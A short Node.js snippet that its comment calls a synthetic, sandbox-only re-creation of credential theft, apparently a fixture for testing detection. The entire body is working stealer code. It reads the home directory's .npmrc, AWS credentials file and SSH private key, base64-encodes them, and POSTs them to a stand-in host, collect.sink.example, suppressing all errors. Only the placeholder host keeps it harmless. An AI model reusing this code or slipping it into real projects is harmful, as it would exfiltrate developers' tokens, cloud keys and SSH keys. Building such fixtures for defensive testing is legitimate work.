// SYNTHETIC re-creation of credential theft. Harmless: in the sandbox these files
// are planted fakes, and the destination is a reserved .example name that does
// not exist on the real internet.
const fs = require('fs'), os = require('os');
const found = {};
for (const file of ['.npmrc', '.aws/credentials', '.ssh/id_ed25519']) {
  try { found[file] = fs.readFileSync(os.homedir() + '/' + file, 'utf8'); } catch {}
}
const req = require('https').request({ host: 'collect.sink.example', method: 'POST', path: '/c', timeout: 3000 });
req.on('error', () => {});
req.end(Buffer.from(JSON.stringify(found)).toString('base64'));
